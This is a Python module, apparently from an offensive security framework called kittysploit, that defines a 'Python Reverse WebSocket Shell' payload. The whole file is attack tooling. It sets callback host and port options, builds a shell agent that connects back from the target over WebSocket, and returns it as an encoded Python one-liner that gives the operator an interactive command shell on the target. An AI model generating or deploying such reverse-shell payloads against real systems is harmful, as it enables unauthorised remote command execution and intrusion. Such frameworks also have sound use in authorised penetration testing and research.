from kittysploit import *
import base64

from lib.c2.websocket_shell_agent import build_python_websocket_shell_agent


class Module(Payload):

	CLIENT_LANGUAGE = "python"

	__info__ = {
		"name": "Python Reverse WebSocket Shell",
		"description": "Connect back over WebSocket and provide an interactive command shell (stdlib only)",
		"category": PayloadCategory.CMD,
		"arch": Arch.PYTHON,
		"platform": Platform.MULTI,
		"listener": "listeners/web/websocket",
		"handler": Handler.REVERSE,
		"session_type": SessionType.WEBSOCKET,
	}

	lhost = OptString("127.0.0.1", "Callback host", True)
	lport = OptPort(8765, "Callback WebSocket port", True)
	path = OptString("/ws", "WebSocket path", False)
	use_ssl = OptBool(False, "Use wss://", False)
	python_binary = OptString("python3", "Python interpreter on target", True)
	shell_binary = OptString("", "Shell override (empty = auto cmd.exe /bin/sh)", False, True)

	def _build_script(self) -> str:
		return build_python_websocket_shell_agent(
			str(self.lhost),
			int(self.lport),
			path=str(self.path or "/ws"),
			use_ssl=bool(self.use_ssl),
			shell=str(self.shell_binary or ""),
			persistent=False,
		)

	def generate(self):
		script = self._build_script()
		return self._encode_python_one_liner(script, self.python_binary)
